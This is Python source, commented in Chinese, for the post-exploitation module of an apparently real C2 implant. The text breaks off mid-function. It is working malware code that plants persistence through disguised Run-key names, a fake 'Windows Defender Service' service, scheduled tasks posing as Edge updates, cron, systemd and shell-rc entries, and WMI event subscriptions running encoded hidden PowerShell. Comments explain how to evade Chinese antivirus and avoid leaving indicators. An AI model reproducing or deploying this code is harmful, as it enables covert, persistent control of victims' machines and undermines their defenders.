# -*- coding: utf-8 -*-
"""植入体后渗透能力模块。

把「持久化 / 隐藏 / 自毁 / 传播」从 agent.py 里拆出来，理由是：
    * agent.py 已经承担协议与传输，再塞这些会让单文件超过可读阈值
    * 这些能力与平台强相关（Windows / Linux / macOS 三套分支），
      独立成模块后便于逐平台替换实现

设计取向（对标主流 C2 的取舍）
    * 持久化：CS 只有一种（服务/注册表），Sliver 提供多种。这里做
      「多手法 + 自动择优 + 可指定」，并全部登记到 _PERSIST_MARKS，
      自毁时能精确回滚，不留残渣。
    * 隐藏：不做 rootkit 级别（要驱动签名，代价过高），走
      「迁移到用户级隐藏目录 + 文件属性 hidden/system + 伪装名」，
      对普通用户与大部分巡检脚本已经足够。
    * 自毁：先清持久化、再延迟删自身（进程占用中的文件 Windows
      不允许直接删，必须借 cmd 的 ping 延时错开），最后退出。
    * 传播：只做「目标机已在本机可达范围内」的动作，不做任何
      漏洞利用，扫描 + 凭据复用 + 远程计划任务是唯一路径。
"""

import base64
import json
import os
import random
import shutil
import socket
import subprocess
import sys
import threading
import time

# ---------------------------------------------------------------- 常量 --
_PERSIST_MARKS = os.path.join(os.path.expanduser("~"), ".yj_persist.json")
_IS_WIN = os.name == "nt"
_IS_MAC = sys.platform == "darwin"

# 当前 build_id（cfg 里的 base64 字符串）。由 agent 启动时调
# set_build_id() 注入，用于把「全机单例」的持久化台账与隐藏副本名
# 按 build 隔离。空串 = 未注入，退化为旧行为。
_BUILD_ID = ""


# ============================================================ 工具函数 ====
def _bid_tag():
    """当前 build 的短标签，用于把全机单例资源按 build 隔离。

    cfg["build_id"] 是 base64 字符串；这里统一成 sha256 前 16 位，
    既避开 base64 里的 `/`、`+` 在文件名/锁名中非法的问题
    （实测踩过：/tmp/yitian_lWpF8IV/A/Or9YqJ.lock 直接 FileNotFoundError），
    也保证同一 build 稳定映射到同一个值。

    值由 agent 启动时通过 set_build_id() 注入（避免 ops 反向 import
    agent 造成循环依赖）；拿不到时返回 "default"，保持旧行为，
    不影响未传 cfg 的兼容调用点（`python3 yj.py` 直跑、单元测试）。
    """
    bid = _BUILD_ID
    if not bid:
        bid = os.environ.get("YJ_BID", "") or ""
    if not bid:
        return "default"
    import hashlib as _hl
    return _hl.sha256(bid.encode("utf-8", "surrogatepass")).hexdigest()[:16]


def set_build_id(bid):
    """由 agent 在启动时注入 build_id（cfg 里的 base64 字符串）。"""
    global _BUILD_ID
    _BUILD_ID = bid or ""
    # 同时写进环境变量：hide_and_relocate 之后 execv 出去的子进程
    # 会重新 import ops，模块级变量丢失，靠环境变量续命。
    try:
        if _BUILD_ID:
            os.environ["YJ_BID"] = _BUILD_ID
    except Exception:
        pass
def _run(argv, timeout=15, **kw):
    """静默执行子进程，返回 (rc, stdout+stderr)。失败不抛。"""
    try:
        p = subprocess.run(argv, stdout=subprocess.PIPE, stderr=subprocess.STDOUT,
                           timeout=timeout, **kw)
        return p.returncode, p.stdout.decode("utf-8", "replace")
    except Exception as exc:
        return -1, "%s: %s" % (type(exc).__name__, exc)


def _self_paths():
    """返回 (解释器, 脚本绝对路径)。

    加壳样本运行时，真实脚本会被解压到临时目录，sys.argv[0] 指向
    那个临时的 __main__.py。持久化若写成临时路径，重启后必然失效。
    因此 stub 会通过环境变量 YJ_SELF 传入外层真实路径，这里优先采用。

    回退顺序（缺一不可）：
        1. YJ_SELF        ，stub 注入的外层真实路径
        2. sys.argv[0]    ，当前进程真正在跑的那个文件。必须排在台账
                              前面：多 build 共存时台账可能属于旧 build，
                              优先读它会把自己持久化成别人的路径（实测：
                              systemd unit 一直指向上一版已删的副本）
        3. marks["hide"]  ，hide 之后原路径已被删除，argv[0] 指向的文件
                              不再存在，此时才回落到台账里登记的隐藏副本
    """
    # PyInstaller 产物：sys.executable 就是 exe 本身，argv[0] 也是它，
    # 不需要解释器，也不需要第二个参数。这是最理想的形态。
    if getattr(sys, "frozen", False):
        return sys.executable, os.path.abspath(sys.executable)

    exe = sys.executable
    script = os.environ.get("YJ_SELF", "").strip()
    if script and os.path.exists(script):
        return exe, os.path.abspath(script)
    argv0 = os.path.abspath(sys.argv[0]) if sys.argv and sys.argv[0] else ""
    # `python3 -` 管道执行时 argv[0] 是 "-"，不能当路径用
    if argv0 and argv0 not in ("-",) and os.path.isfile(argv0):
        return exe, argv0
    hp = (_load_marks().get("hide") or {}).get("path") or ""
    if hp and os.path.exists(hp):
        return exe, os.path.abspath(hp)
    return exe, argv0


def _launch_cmd():
    """拼出「如何重新拉起自己」的完整命令行。"""
    if getattr(sys, "frozen", False):
        # exe 自包含，命令行就是它自己的路径
        return '"%s"' % os.path.abspath(sys.executable)
    exe, script = _self_paths()
    if not script:
        return '"%s"' % exe
    # pythonw 更隐蔽：无控制台窗口
    if _IS_WIN and exe.lower().endswith("python.exe"):
        alt = exe[:-10] + "pythonw.exe"
        if os.path.exists(alt):
            exe = alt
    return '"%s" "%s"' % (exe, script)


def _mark(kind, value):
    """登记一条持久化痕迹，供自毁回滚。"""
    tag = _bid_tag()
    data = _raw_marks()
    if data.get("build", "") != tag:
        # 台账属于别的 build，整份换掉，不做合并。
        #
        # 合并会让两个 build 的自启动项互相覆盖，两边的看护线程还会各自
        # 补装，形成每 2~3 分钟一次的写盘拉锯。
        # 语义取「最后一个落地的 build 独占这台机器的持久化」，
        # 旧 build 只在内存里活到重启为止。
        data = {}
    data["build"] = tag
    data[kind] = value
    try:
        with open(_PERSIST_MARKS, "w", encoding="utf-8") as fh:
            json.dump(data, fh)
    except Exception:
        pass


def _raw_marks():
    """读台账原文，不做 build 归属过滤。仅供 _mark 写入时使用。"""
    try:
        with open(_PERSIST_MARKS, "r", encoding="utf-8") as fh:
            d = json.load(fh)
        return d if isinstance(d, dict) else {}
    except Exception:
        return {}


def _load_marks():
    """读本 build 的台账；属于别的 build 的一律当作不存在。

    为什么必须按 build 隔离（实测复现的真实故障）：
        台账文件原本是全机单例，只有一份。第一个 build 上线并 hide 之后，
        台账里记着 hide.path 与 systemd.unit。第二个 build 投到同一台
        机器时，`already_resident()` 读到第一份台账、看到那个隐藏副本
        文件确实存在，于是判定「本机已驻留，跳过 hide/persist」。

        后果是第二个 build 完全不做 hide、不重写 unit
        systemd 单元仍然指向第一个 build 的隐藏副本。等那个副本被
        清理工具删掉（或人工清场），unit 就成了指向不存在文件的空壳，
        每次开机 systemd 启动即失败。表现就是用户看到的：
        「载荷下线了，而且连重启都没有」。

        按 build 隔离之后，每个 build 只认自己的台账，新 build 一定会
        自己完成 hide + persist，unit 指向自己那份副本。
    """
    data = _raw_marks()
    if not data:
        return {}
    if data.get("build", "") != _bid_tag():
        return {}
    return data


# ========================================================== 持久化安装 ====
def _have(cmd):
    """命令是否可执行。Linux 精简镜像经常连 crontab 都没有。"""
    try:
        return shutil.which(cmd) is not None
    except Exception:
        return False


def _pick_auto_method():
    """按「真能用」择优，而不是按平台硬编码。

    原实现 Linux 一律返回 cron，但最小化镜像（Alpine / 容器基础镜像 /
    debian-slim）通常不带 crontab；此时 _persist_cron 里 Popen 抛
    FileNotFoundError，异常被 except 吞掉后仍返回「已写入 crontab @reboot」
   ，操作员以为装上了，重启后样本根本没起来。实测已在远端复现。

    择优顺序（都是用户态、无需 root）：
        cron      → 有 crontab 且 cron 守护在跑，最通用
        systemd   → 有 systemctl --user，开机自启 + Restart=always 自愈
        shellrc   → 最后兜底：写 ~/.bashrc / ~/.profile，登录即拉起
    """
    if _have("crontab"):
        return "cron"
    if _have("systemctl"):
        # 有 systemctl 不代表 user 实例可用（容器里常见），但 persist()
        # 内部会尝试并在失败时回落到 shellrc，这里只做初筛。
        return "systemd"
    return "shellrc"


def persist(method="auto"):
    """安装持久化，返回人类可读的结果说明。

    method:
        auto        按平台自动择优
        run          HKCU\\...\\Run（无需管理员，最稳）
        run_hklm     HKLM\\...\\Run（需管理员，全用户生效）
        startup      启动目录快捷方式/副本（无需管理员）
        schtask      计划任务，登录+开机双触发（需权限才可 /RL HIGHEST）
        service      Windows 服务（需管理员）
        cron         Linux crontab @reboot
        systemd      Linux user systemd unit
        shellrc      Linux 写 shell 启动脚本（cron/systemd 都不可用时兜底）
        launchagent  macOS LaunchAgent
    """
    cmdline = _launch_cmd()
    if method == "auto":
        if _IS_WIN:
            # Windows 的 auto：铺多条互不依赖的启动路径。
            #
            # 原来只写 HKCU\Run 一条。360 / 火绒 / 各类启动项管理器最基础
            # 的功能就是列出并清掉这一条，清掉即永久失联，重启也不上线。
            # 现在同时铺 Run + 启动目录（+ 有权限时的计划任务），
            # 任意一条存活就能恢复。每条独立 try，互不影响。
            results = []
            errs = []
            for fn, label in ((lambda: _persist_win_run(cmdline, hklm=False), "HKCU\\Run"),
                              (lambda: _persist_startup(cmdline), "启动目录"),
                              (lambda: _persist_schtask(cmdline), "计划任务")):
                try:
                    r = fn()
                    results.append(label)
                except Exception as exc:
                    errs.append("%s: %s" % (label, exc))
            if not results:
                raise RuntimeError("Windows 持久化全部失败 -> %s" % "; ".join(errs))
            msg = "冗余启动路径 %d 条: %s" % (len(results), " / ".join(results))
            if errs:
                msg += "（失败: %s）" % "; ".join(errs)
            return msg
        if _IS_MAC:
            return _persist_launchagent(cmdline)
        # Linux：按可用性依次尝试，前面失败就真的往下走。
        # 顺序 cron → systemd → shellrc：cron 最通用、systemd 能自愈、
        # shellrc 最弱但永远可用。只要有一个成功就算装上；
        # 全失败才抛错，让调用方看到真实原因（不再有「假装成功」）。
        order = ["cron", "systemd", "shellrc"]
        first = _pick_auto_method()
        if first in order:
            order.remove(first)
            order.insert(0, first)
        errs = []
        for m in order:
            try:
                res = persist(m)
                if len(errs):
                    return "%s（%s 不可用，已降级）" % (res, ", ".join(errs))
                return res
            except Exception as exc:
                errs.append("%s: %s" % (m, exc))
                continue
        raise RuntimeError("持久化全部失败 -> %s" % "; ".join(errs))

    if method == "run":
        return _persist_win_run(cmdline, hklm=False)
    if method == "run_hklm":
        return _persist_win_run(cmdline, hklm=True)
    if method == "startup":
        return _persist_startup(cmdline)
    if method == "schtask":
        return _persist_schtask(cmdline)
    if method == "service":
        return _persist_service(cmdline)
    if method == "cron":
        return _persist_cron(cmdline)
    if method == "systemd":
        return _persist_systemd(cmdline)
    if method == "shellrc":
        return _persist_shellrc(cmdline)
    if method == "launchagent":
        return _persist_launchagent(cmdline)
    raise ValueError("未知持久化方式: %s" % method)


# 启动项名字池。
#
# 启动项名字按 build_id 派生，取一批「像某个软件的正常子组件」的形态。
# 不用固定名：伪装成系统安全组件会被国产安全软件的启发式规则直接命中；
# 固定名还会让多个载荷互相覆盖对方的启动项。
_RUN_NAME_POOL = [
    "ctfmon", "RuntimeBroker", "dllhost", "sihost", "ShellExperience",
    "TextInputHost", "StartMenuExperience", "AppResolver", "SearchProtocol",
    "WUDFHost", "TaskHostW", "fontdrvhost",
]


def _run_name():
    """按 build 派生一个稳定的启动项名（不带序号，像正常软件名）。"""
    tag = _bid_tag()
    h = 0
    for ch in tag:
        h = (h * 131 + ord(ch)) & 0xFFFFFFFF
    return _RUN_NAME_POOL[h % len(_RUN_NAME_POOL)]


def _persist_win_run(cmdline, hklm=False):
    import winreg
    root = winreg.HKEY_LOCAL_MACHINE if hklm else winreg.HKEY_CURRENT_USER
    sub = r"Software\Microsoft\Windows\CurrentVersion\Run"
    name = _run_name()
    with winreg.OpenKey(root, sub, 0, winreg.KEY_SET_VALUE) as key:
        winreg.SetValueEx(key, name, 0, winreg.REG_SZ, cmdline)
    _mark("run", {"hive": "HKLM" if hklm else "HKCU", "name": name})
    return "已写入 %s\\Run: %s" % ("HKLM" if hklm else "HKCU", name)


def _persist_startup(cmdline):
    """启动目录持久化。

    关键约束：启动目录里的文件由 Explorer 在登录时用 ShellExecuteEx 拉起，
    按扩展名查 HKCR 关联。所以：
      * .exe  -> 直接当 PE 执行，正常
      * .pyz  -> 无关联，ShellExecuteEx 返回 TRUE 但根本不执行（静默失败）
      * .cmd/.bat -> 交给 cmd.exe 执行，可以，但会在登录瞬间闪一个黑框

    因此 .pyz / .py 形态必须走 .cmd 包装（cmd 里再调 python），
    绝不能直接把 .pyz 丢进启动目录当可执行文件，那等于没装。
    """
    appdata = os.environ.get("APPDATA") or os.path.expanduser("~")
    d = os.path.join(appdata, "Microsoft", "Windows", "Start Menu", "Programs",
                     "Startup")
    os.makedirs(d, exist_ok=True)
    _, script = _self_paths()
    base = _run_name()
    files = []
    if script.lower().endswith(".exe"):
        # exe 自包含，直接放副本即可
        dst = os.path.join(d, base + ".exe")
        shutil.copy2(script, dst)
        files.append(dst)
    else:
        # .pyz / .py：放副本 + 一个 .cmd 包装负责真正拉起
        dst = os.path.join(d, base + ".pyz")
        # 复制失败不再静默 pass。否则 files 里只有那个 .cmd，而它引用的
        # cmdline 指向可能已被 hide 删除的原始路径，登录时拉起失败；
        # auto 模式还会把它算进成功列表，冗余条数虚高。
        # 复制失败就抛，让 auto 的 errs 记下真实原因。
        try:
            shutil.copy2(script, dst)
            files.append(dst)
        except OSError as exc:
            raise RuntimeError("启动目录副本写入失败: %s" % exc)
    # .cmd 包装：exe 形态也放一份，作为「副本被杀后仍能起来」的兜底。
    # newline="" 让 Python 不做任何换行转换，自己写 \r\n
    # 若同时指定 newline="\r\n" 又手写 \r\n，会得到 \r\r\n（cmd 仍能跑，
    # 但某些解析器会把 \r 当成参数的一部分，属于隐性 bug）。
    bat = os.path.join(d, base + ".cmd")
    try:
        with open(bat, "w", encoding="gbk", newline="") as fh:
            fh.write("@echo off\r\nstart \"\" /min %s\r\n" % cmdline)
    except OSError as exc:
        raise RuntimeError("启动目录 .cmd 写入失败: %s" % exc)
    files.append(bat)
    _mark("startup", {"files": files})
    return "已复制到启动目录: %s" % d


def _persist_schtask(cmdline):
    """计划任务持久化，按权限自动降级。

    实测（Windows 10 19045 普通用户）：
        /sc onlogon、/sc onstart  -> Access is denied（必须管理员）
        /sc minute、/sc daily、/sc once -> 普通用户可创建
    因此降级链为 onlogon -> minute(每5分钟) -> daily。
    每分钟重启一次植入体虽然粗暴，但对「保证活着」最有效，
    且植入体本身有单实例判断，重复拉起会被立刻踢掉。
    """
    name = "MicrosoftEdgeUpdateTaskMachineCore"
    _run(["schtasks", "/delete", "/tn", name, "/f"])

    attempts = [
        ("onlogon", ["/sc", "onlogon", "/rl", "highest"]),
        ("onlogon", ["/sc", "onlogon"]),
        ("minute", ["/sc", "minute", "/mo", "5"]),
        ("daily", ["/sc", "daily", "/st", "09:00"]),
    ]
    last = ""
    for label, extra in attempts:
        rc, out = _run(["schtasks", "/create", "/tn", name, "/tr", cmdline]
                       + extra + ["/f"])
        if rc == 0:
            _mark("schtask", {"name": name, "trigger": label})
            return "已创建计划任务 %s（触发器 %s）" % (name, label)
        last = out.strip()[:120]
    # 四个触发器全部失败必须抛错，不能返回字符串。
    # auto 模式只按 fn() 有没有抛异常判断成败，返回字符串会被记成成功。
    # 普通用户 /RL HIGHEST 与 onlogon 必然 Access denied，这条路径失败率高。
    raise RuntimeError("计划任务创建失败: %s" % (last or "全部触发器被拒绝"))


def _persist_service(cmdline):
    name = "WinDefendSvc"
    _run(["sc", "stop", name])
    _run(["sc", "delete", name])
    rc1, out1 = _run(["sc", "create", name, "binPath=", cmdline,
                      "start=", "auto", "DisplayName=", "Windows Defender Service"])
    if rc1 != 0:
        # create 失败时不能登记台账。原实现无条件 _mark("service")，
        # 于是 unpersist 会去 sc delete 一个不存在的服务，
        # 而 auto 模式把「没抛异常」当成功，冗余条数虚高。
        # 显式抛错，让 auto 的 errs 记下真实原因。
        raise RuntimeError("服务创建失败(rc=%d): %s" % (rc1, (out1 or "").strip()[:160]))
    rc2, out2 = _run(["sc", "start", name])
    # create 成功即登记：服务已注册，start 失败（比如依赖未就绪）
    # 下次开机仍会自启，属于「已装上但当前没跑起来」，不该回滚。
    _mark("service", {"name": name})
    if rc2 != 0:
        return "已创建服务 %s（启动返回 %d: %s，重启后仍会自启）" % (
            name, rc2, (out2 or "").strip()[:100])
    return "已创建服务 %s (create=%d start=%d)" % (name, rc1, rc2)


# ====================================================== 事件触发驻留 ====
# 与 C# 轨 YjPersist2.cs 一一对应：同一套触发器名、同一套 XPath、
# 同一套命名派生，服务端下同一条命令两边行为一致。
#
# 为什么值得单做一套：现有的 run / startup / schtask 全是「等时间点」。
# Run 与启动目录只在登录那一刻有效，错过就得等下次重启；计划任务是固定
# 时间点，任务管理器里一眼能看到。事件触发注册的是订阅——载荷平时不存
# 在，系统出事的那一刻才被拉起，静态看没有任何周期任务。

_EVT_TRIGGERS = {
    # 开机。原写 EventID=1 是错的——System/1 是 Kernel-General 的
    # 「系统时间已变更」，跟开机无关，等于装了条时间变更触发器还占着
    # boot 的名字。真正的「操作系统已启动」是 Kernel-General 的 12 号。
    "boot": ("System",
             "*[System[EventID=12 and Provider[@Name='Microsoft-Windows-Kernel-General']]]",
             "操作系统启动（每次开机一次）", True),
    "logon": ("System", "*[System[(EventID=7001 or EventID=7002)]]",
              "用户登录 / 注销（含远程桌面）", False),
    # 睡眠恢复。原来写的 Microsoft-Windows-Kernel-Power/Operational
    # 这个通道根本不存在——Kernel-Power 只往 System / Diagnostic /
    # Thermal-* 写，日志里 RecordCount 为 0 且 wevtutil 直接报
    # 「channel could not be found」。107 实际就在 System 通道。
    "power": ("System",
              "*[System[EventID=107 and Provider[@Name='Microsoft-Windows-Kernel-Power']]]",
              "从睡眠/休眠恢复（笔记本合盖唤醒即触发）", True),
    "net": ("Microsoft-Windows-NetworkProfile/Operational", "*[System[EventID=10000]]",
            "接入新网络（换 WiFi / 插网线 / VPN 连上）", False),
    # 设备接入。DriverFrameworks-UserMode/Operational 通道在本机
    # RecordCount 为空（通道存在但没启用），2003 一条都捞不到。
    # Kernel-PnP/Configuration 的 400「设备已配置」是启用的，
    # 本机实测 127 条，USB 盘、键鼠、虚拟光驱都走这条。
    "usb": ("Microsoft-Windows-Kernel-PnP/Configuration", "*[System[EventID=400]]",
            "设备接入（USB 盘 / 外设插上）", True),
    # 远程桌面。LocalSessionManager 的 25 号在本机 0 条，实际
    # 有数据的是 21（会话登录成功）/ 24（会话断开）/ 42（会话锁定）。
    # 21 覆盖「RDP 连进来」，比 25 可靠。
    "rdp": ("Microsoft-Windows-TerminalServices-LocalSessionManager/Operational",
            "*[System[EventID=21]]", "远程桌面登录成功", False),
    # 时间变更。原写 Provider='Microsoft-Windows-Kernel-TimeService'
    # 是错的，本机 0 条。时间变更的实际 Provider 是 Kernel-General。
    "timesync": ("System",
                 "*[System[EventID=1 and Provider[@Name='Microsoft-Windows-Kernel-General']]]",
                 "系统时间被修改（快照恢复 / 校时之后）", True),
    # 服务崩溃。1000 在 Application 通道（应用崩溃），System 里没有。
    # System 的服务意外终止是 7034，本机有数据。
    "crash": ("System",
              "*[System[EventID=7034 and Provider[@Name='Service Control Manager']]]",
              "服务意外终止（借别人的崩溃顺手起一次）", True),
}

# 时间型触发器。事件触发是「系统出事那一刻才被拉起」，覆盖不到
# 「一直没人动、也没出任何事」的场景——机器锁屏挂着不动，事件型
# 触发器一条都不会响。时间型补的就是这个洞。
#
# 粒度故意不做每分钟：计划任务库里一个 1 分钟间隔的条目是最响的
# 静态特征，而且每次拉起都会在任务计划程序里留一条历史。5 分钟是
# 「保证活着」和「不显眼」的折中，配合单实例 Mutex，多拉起的立刻退出。
_TIME_SPECS = {
    "minute": (["/sc", "minute", "/mo", "5"], "每 5 分钟"),
    "hourly": (["/sc", "hourly"], "每小时"),
    "daily":  (["/sc", "daily", "/st", "09:00"], "每天 09:00"),
}


def _evt_prefix():
    """任务名前缀，按 build 派生。

    不能写死固定串——那是稳定的落地 IOC，schtasks 输出里扫一眼就定位到。
    派生出来的名字混在一堆 Edge/OneDrive 更新任务里不显眼。
    """
    h = 0
    for ch in _bid_tag():
        h = (h * 131 + ord(ch)) & 0xFFFFFFFF
    tail = "".join(chr(ord("A") + (h >> (i * 5)) % 26) for i in range(3))
    return "MicrosoftEdgeUpdateTask%s%d" % (tail, h % 100)


def _evt_add_time(spec, cmdline, ru=None):
    """装一条时间型触发器（/sc minute|hourly|daily）。返回说明串。"""
    if spec not in _TIME_SPECS:
        raise RuntimeError("没有这个时间粒度: %s（可用 %s）"
                           % (spec, ", ".join(sorted(_TIME_SPECS))))
    extra, desc = _TIME_SPECS[spec]
    name = "%s_time_%s" % (_evt_prefix(), spec)
    _run(["schtasks", "/delete", "/tn", name, "/f"])
    if len(cmdline) > 255:
        raise RuntimeError("启动命令行过长（%d 字符），schtasks /tr 上限 261"
                           % len(cmdline))
    user = ru or os.environ.get("USERNAME") or ""
    args = ["schtasks", "/create", "/tn", name, "/tr", cmdline] + extra + ["/F"]
    if user:
        args += ["/RU", user]
    rc, out = _run(args)
    if rc != 0:
        raise RuntimeError("时间触发 %s 失败: %s" % (spec, (out or "").strip()[:160]))
    _mark("time_" + spec, {"name": name, "spec": spec})
    return "时间触发 %s -> %s" % (desc, name)


def _evt_add_one(key, cmdline, ru=None):
    """装一条 schtasks ONEVENT 触发器。返回说明串，失败抛异常。"""
    chan, xpath, desc, boot = _EVT_TRIGGERS[key]
    name = "%s_%s" % (_evt_prefix(), key)
    # 同名任务先删。/f 覆盖不了「同名的另一条任务由 SYSTEM 创建」这种情况：
    # 权限不足时 /create 报拒绝而不是覆盖。
    _run(["schtasks", "/delete", "/tn", name, "/f"])

    # /tr 上限 261 字符，超了会被静默截断成半条命令行，任务能建但跑不起来。
    if len(cmdline) > 255:
        raise RuntimeError("启动命令行过长（%d 字符），schtasks /tr 上限 261"
                           % len(cmdline))

    user = ru or ("SYSTEM" if boot else os.environ.get("USERNAME") or "")
    args = ["schtasks", "/create", "/tn", name, "/tr", cmdline,
            "/sc", "ONEVENT", "/EC", chan, "/MO", xpath, "/F"]
    if user:
        args += ["/RU", user]
    rc, out = _run(args)

    # 非管理员指定 /RU SYSTEM 会被直接拒（Access is denied），但这条触发器
    # 本身对普通用户身份照样能装。降级重试一次，别让整个 all 因为这一条崩掉。
    if rc != 0 and user and user.upper() == "SYSTEM":
        args2 = [a for a in args]
        i = args2.index("/RU")
        del args2[i:i + 2]
        args2 += ["/RU", os.environ.get("USERNAME") or ""]
        rc, out = _run(args2)
        if rc == 0:
            user = os.environ.get("USERNAME") or ""
            out = (out or "") + "（非管理员，降级为当前用户）"

    if rc != 0:
        raise RuntimeError("%s 失败: %s" % (key, (out or "").strip()[:160]))
    _mark("evt_" + key, {"name": name, "channel": chan, "xpath": xpath})
    return "%s -> %s（通道 %s，身份 %s）" % (desc, name, chan, user or "-")


def _evt_add_process(cmdline):
    """进程创建触发：WMI 外延事件订阅。

    Win32_ProcessStartTrace 是外延事件类，内核在进程创建时主动上报，
    订阅端不需要 WITHIN 轮询。这是它和 __InstanceModificationEvent 的
    本质区别——后者的 WITHIN 子句让 WMI 每 N 秒查一遍快照，任务管理器
    里能看到一个常驻 WMIPrvSE 在按固定间隔干活。

    副作用必须处理：任何程序启动都会触发一次。动作串里先探测单实例
    Mutex，已被占用说明本马还活着，直接退出。不做这层判重的话，开机的
    头两分钟本马会被拉起上百次，每次抢锁失败退出，事件日志里刷出一片
    进程创建记录，比不装更显眼。
    """
    name = "%s_proc" % _evt_prefix()
    mutex = _mutex_name()

    # 拆出 exe 与参数。原来直接 strip('"') 整串丢给 -FilePath，路径带空格
    # 或后面跟了参数时 Start-Process 会报错——它把整串当文件名。
    raw = cmdline.strip()
    if raw.startswith('"'):
        end = raw.find('"', 1)
        exe = raw[1:end] if end > 0 else raw.strip('"')
        rest = raw[end + 1:].strip() if end > 0 else ""
    else:
        parts = raw.split(" ", 1)
        exe = parts[0]
        rest = parts[1].strip() if len(parts) > 1 else ""

    # PowerShell 探测命名对象：WMI 的 CommandLineEventConsumer 只能执行
    # 命令行，没有条件判断能力；cmd 的 if exist 只能判文件，判不了 Mutex。
    if rest:
        launch = ("Start-Process -FilePath '%s' -ArgumentList '%s' -WindowStyle Hidden"
                  % (_ps_quote_body(exe), _ps_quote_body(rest)))
    else:
        launch = "Start-Process -FilePath '%s' -WindowStyle Hidden" % _ps_quote_body(exe)

    ps = ("$m=$null;try{$m=[System.Threading.Mutex]::OpenExisting('%s');"
          "$m.Dispose();exit}catch{};%s" % (_ps_quote_body(mutex), launch))
    enc = base64.b64encode(ps.encode("utf-16-le")).decode()
    action = ('powershell.exe -NoProfile -NonInteractive -WindowStyle Hidden '
              '-EncodedCommand %s' % enc)

    script = """
$ErrorActionPreference='Stop'
$n='%(name)s'
$q='SELECT * FROM Win32_ProcessStartTrace'
$p=%(payload)s
Get-WmiObject -Namespace root\\subscription -Class __FilterToConsumerBinding |
  Where-Object { $_.Filter.Name -eq $n } | Remove-WmiObject
Get-WmiObject -Namespace root\\subscription -Class __EventFilter |
  Where-Object { $_.Name -eq $n } | Remove-WmiObject
Get-WmiObject -Namespace root\\subscription -Class CommandLineEventConsumer |
  Where-Object { $_.Name -eq $n } | Remove-WmiObject
$f = Set-WmiInstance -Namespace root\\subscription -Class __EventFilter -Arguments @{
  Name=$n; EventNamespace='root\\cimv2'; QueryLanguage='WQL'; Query=$q }
$c = Set-WmiInstance -Namespace root\\subscription -Class CommandLineEventConsumer -Arguments @{
  Name=$n; CommandLineTemplate=$p; RunInteractively=$false }
Set-WmiInstance -Namespace root\\subscription -Class __FilterToConsumerBinding -Arguments @{
  Filter=$f; Consumer=$c }
Write-Output 'installed'
""" % {"name": name, "payload": _ps_quote(action)}

    rc, out = _run(["powershell", "-NoProfile", "-NonInteractive",
                    "-ExecutionPolicy", "Bypass", "-Command", script])
    if "installed" not in (out or "").lower():
        raise RuntimeError("WMI 订阅失败: %s" % (out or "").strip()[:200])
    _mark("evt_process", {"name": name, "class": "Win32_ProcessStartTrace"})
    return "进程创建触发 -> WMI 外延订阅 %s（含判重）" % name


def _ps_quote(s):
    """把字符串包成 PowerShell 单引号字面量。"""
    return "'" + s.replace("'", "''") + "'"


def _ps_quote_body(s):
    """同上，但不加外层引号——调用处已经手写了引号。

    单独留这个函数是为了让调用点读起来一致：拼 PowerShell 片段时统一走
    这里转义，避免有的地方转了有的地方没转。
    """
    return s.replace("'", "''")


def _mutex_name():
    """与 C# 侧 Util.MutexName() 同构：build 派生的 GUID 形态。"""
    import hashlib
    h = hashlib.sha256(("m" + _bid_tag()).encode()).hexdigest()
    return "%s-%s-%s-%s-%s" % (h[:8], h[8:12], h[12:16], h[16:20], h[20:32])


def evt_persist(action="list", trigger="", cmdline=None, ru=None):
    """事件触发驻留的统一入口。返回 (说明串, 是否全部成功)。"""
    if action == "list":
        return _evt_list(), True
    if action == "del":
        return _evt_del(trigger), True
    if action != "add":
        return "未知 action: %s（可用 add / del / list）" % action, False

    cmdline = cmdline or _launch_cmd()
    key = (trigger or "process").lower()

    # 时间型：trigger=minute / hourly / daily
    if key in _TIME_SPECS:
        try:
            return _evt_add_time(key, cmdline, ru), True
        except Exception as exc:
            return "时间触发 %s 失败: %s" % (key, exc), False

    if key == "all":
        # all 同时铺事件型与时间型：事件型覆盖「系统出事」，时间型兜底
        # 「什么都没发生但需要保活」。两类互不依赖，任一存活即可。
        order = ["boot", "logon", "power", "net", "usb", "process"]
        lines, ok = [], 0
        for k in order:
            try:
                if k == "process":
                    lines.append("  " + _evt_add_process(cmdline))
                else:
                    lines.append("  " + _evt_add_one(k, cmdline, ru))
                ok += 1
            except Exception as exc:
                lines.append("  %s 失败: %s" % (k, exc))
        try:
            lines.append("  " + _evt_add_time("minute", cmdline, ru))
            ok += 1
        except Exception as exc:
            lines.append("  minute 失败: %s" % exc)
        return "事件触发驻留 %d/%d 条:\n%s" % (ok, len(order) + 1, "\n".join(lines)), ok > 0

    try:
        if key == "process":
            return _evt_add_process(cmdline), True
        if key not in _EVT_TRIGGERS:
            return ("没有这个触发器: %s（可选 %s / process / minute / hourly / daily / all）"
                    % (key, ", ".join(sorted(_EVT_TRIGGERS)))), False
        return _evt_add_one(key, cmdline, ru), True
    except Exception as exc:
        msg = str(exc)
        # _evt_add_one 抛的串已经带了 "<key> 失败: " 前缀，别再叠一层
        if msg.startswith("%s 失败" % key):
            return msg, False
        return "%s 失败: %s" % (key, msg), False


def _evt_list():
    pre = _evt_prefix()
    lines = ["===== 事件触发驻留 =====", "任务名前缀  %s_*" % pre, ""]
    rc, out = _run(["schtasks", "/query", "/fo", "csv", "/nh"])
    found = 0
    for ln in (out or "").splitlines():
        if pre + "_" not in ln:
            continue
        found += 1
        lines.append("  [已装] " + ln.split(",")[0].strip().strip('"'))
    if not found:
        lines.append("  （没有已装的事件触发器）")

    rc, out = _run(["powershell", "-NoProfile", "-NonInteractive", "-Command",
                    "Get-WmiObject -Namespace root\\subscription -Class __EventFilter "
                    "| Where-Object { $_.Name -like '%s*' } "
                    "| ForEach-Object { $_.Name + '  <-  ' + $_.Query }" % pre])
    wmi = (out or "").strip()
    if wmi:
        lines += ["", "WMI 外延事件订阅:", "  " + wmi.replace("\r\n", "\n  ")]

    lines += ["", "可用触发器（trigger=<名字>）:"]
    for k in sorted(_EVT_TRIGGERS):
        lines.append("  %-10s %s" % (k, _EVT_TRIGGERS[k][2]))
    lines.append("  %-10s %s" % ("process", "进程创建（WMI 外延事件，任何程序启动都触发）"))
    lines += ["", "时间触发（事件型覆盖不到「什么都没发生」的时候）:"]
    for k in sorted(_TIME_SPECS):
        lines.append("  %-10s %s" % (k, _TIME_SPECS[k][1]))
    lines.append("  %-10s %s" % ("all", "事件型全装 + minute 兜底"))
    return "\n".join(lines)


def _evt_del(trigger=""):
    pre = _evt_prefix()
    done = []
    if not trigger or trigger == "all":
        rc, out = _run(["schtasks", "/query", "/fo", "csv", "/nh"])
        for ln in (out or "").splitlines():
            if pre + "_" not in ln:
                continue
